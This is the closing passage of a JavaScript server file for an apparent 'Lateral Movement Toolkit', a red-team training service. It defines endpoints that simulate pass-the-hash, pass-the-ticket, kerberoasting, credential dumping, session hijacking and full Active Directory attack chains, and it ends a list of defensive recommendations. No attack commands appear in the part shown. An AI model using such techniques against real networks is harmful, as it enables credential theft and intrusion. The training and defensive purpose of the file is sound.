      "Implement email filtering and sandboxing to block initial phishing",
      "Enable Attack Surface Reduction (ASR) for macro execution",
      "Deploy Credential Guard and LSA Protection (RunAsPPL)",
      "Implement network segmentation to limit lateral movement",
      "Enable Protected Users group to disable NTLM for privileged accounts",
      "Deploy SIEM with behavioral analytics for anomaly detection",
      "Monitor for DCSync replication requests (Event 4662)",
      "Implement just-in-time (JIT) privileged access",
      "Regularly rotate KRBTGT password (twice to invalidate Golden Tickets)",
      "Conduct regular Red Team exercises to validate detective controls"
    ]
  };
}

// ============================================================================
// API ROUTES
// ============================================================================

// Root endpoint - Service Information
app.get('/', (c) => {
  return c.json({
    service: "Lateral Movement Toolkit",
    version: "1.0.0",
    description: "Enterprise Lateral Movement Simulation Toolkit for authorized red team exercises and security training",
    disclaimer: "⚠️ AUTHORIZED USE ONLY - This toolkit is for authorized penetration testing and security education purposes only.",
    endpoints: {
      "POST /pth/pass-the-hash": "Simulate Pass-the-Hash attack technique",
      "POST /ptt/pass-the-ticket": "Simulate Pass-the-Ticket attack technique",
      "POST /kerberoast/enum": "Enumerate kerberoastable accounts and simulate attack",
      "POST /credentials/dump": "Simulate credential dumping techniques",
      "POST /remote/exec": "Simulate remote execution techniques",
      "POST /session/hijack": "Simulate session hijacking techniques",
      "GET /domain/trusts": "Analyze domain trust relationships and abuse vectors",
      "GET /bloodhound/paths": "Analyze attack paths using BloodHound methodology",
      "GET /techniques/mitre": "Get MITRE ATT&CK technique mappings",
      "POST /simulate/full-chain": "Generate full lateral movement attack chain simulation"
    },
    documentation: "Each endpoint returns educational information about attack procedures, detection signatures, and prevention recommendations.",
    port: 3066
  });
});

// POST /pth/pass-the-hash
app.post('/pth/pass-the-hash', async (c) => {
  const body = await c.req.json().catch(() => ({}));
  const response = generatePassTheHashResponse(body);
  return c.json(response);
});

// POST /ptt/pass-the-ticket
app.post('/ptt/pass-the-ticket', async (c) => {
  const body = await c.req.json().catch(() => ({}));
  const response = generatePassTheTicketResponse(body);
  return c.json(response);
});

// POST /kerberoast/enum
app.post('/kerberoast/enum', async (c) => {
  const body = await c.req.json().catch(() => ({}));
  const response = generateKerberoastResponse(body);
  return c.json(response);
});

// POST /credentials/dump
app.post('/credentials/dump', async (c) => {
  const body = await c.req.json().catch(() => ({}));
  const response = generateCredentialDumpResponse(body);
  return c.json(response);
});

// POST /remote/exec
app.post('/remote/exec', async (c) => {
  const body = await c.req.json().catch(() => ({}));
  const response = generateRemoteExecResponse(body);
  return c.json(response);
});

// POST /session/hijack
app.post('/session/hijack', async (c) => {
  const body = await c.req.json().catch(() => ({}));
  const response = generateSessionHijackResponse(body);
  return c.json(response);
});

// GET /domain/trusts
app.get('/domain/trusts', (c) => {
  const response = generateDomainTrustResponse();
  return c.json(response);
});

// GET /bloodhound/paths
app.get('/bloodhound/paths', (c) => {
  const response = generateBloodhoundPathsResponse();
  return c.json(response);
});

// GET /techniques/mitre
app.get('/techniques/mitre', (c) => {
  const techniques = getMitreTechniques();
  return c.json({
    framework: "MITRE ATT&CK",
    version: "Enterprise v14",
    lastUpdated: "2024",
    categories: techniques,
    referenceUrl: "https://attack.mitre.org/matrices/enterprise/"
  });
});

// POST /simulate/full-chain
app.post('/simulate/full-chain', async (c) => {
  const config = await c.req.json().catch(() => ({
    scenario: "initial-compromise-to-da",
    includeCommands: true,
    includeDetection: true
  }));
  
  const simulation = generateFullChainSimulation(config);
  return c.json(simulation);
});

// Health check endpoint
app.get('/health', (c) => {
  return c.json({
    status: "operational",
    timestamp: new Date().toISOString(),
    uptime: process.uptime()
  });
});

// ============================================================================
// START SERVER
// ============================================================================

console.log(`
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║   🔐 LATERAL MOVEMENT TOOLKIT                                ║
║   ─────────────────────────────                               ║
║   Enterprise Security Simulation Service                     ║
║                                                              ║
║   ⚠️  AUTHORIZED USE ONLY                                   ║
║   For Red Team Exercises & Security Training                 ║
║                                                              ║
╠══════════════════════════════════════════════════════════════╣
║                                                              ║
║   Port:     3066                                             ║
║   Status:   Starting...                                      ║
║   Docs:     http://localhost:3066                            ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
`);

serve({ fetch: app.fetch, port: 3066 }, (info) => {
  console.log(`\n✅ Server running on http://localhost:${info.port}`);
  console.log(`\n📋 Available Endpoints:`);
  console.log(`   GET  /                        - Service Information`);
  console.log(`   POST /pth/pass-the-hash       - Pass-the-Hash Simulation`);
  console.log(`   POST /ptt/pass-the-ticket     - Pass-the-Ticket Simulation`);
  console.log(`   POST /kerberoast/enum         - Kerberoasting Simulation`);
  console.log(`   POST /credentials/dump        - Credential Dumping Simulation`);
  console.log(`   POST /remote/exec             - Remote Execution Simulation`);
  console.log(`   POST /session/hijack          - Session Hijacking Simulation`);
  console.log(`   GET  /domain/trusts           - Domain Trust Analysis`);
  console.log(`   GET  /bloodhound/paths        - Attack Path Analysis`);
  console.log(`   GET  /techniques/mitre        - MITRE ATT&CK Mapping`);
  console.log(`   POST /simulate/full-chain     - Full Chain Simulation`);
  console.log(`   GET  /health                  - Health Check\n`);
});
